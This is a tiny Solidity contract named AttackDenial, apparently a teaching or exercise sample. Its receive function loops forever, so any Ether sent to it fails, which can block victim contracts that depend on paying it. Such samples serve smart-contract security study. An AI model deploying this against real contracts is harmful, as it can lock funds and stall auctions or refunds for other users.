//SPDX-Licene-Identifier: MIT

pragma solidity ^0.8.0;

contract AttackDenial {
    receive() external payable {
        while (true) {
            //loops for ever
        }
    }
}
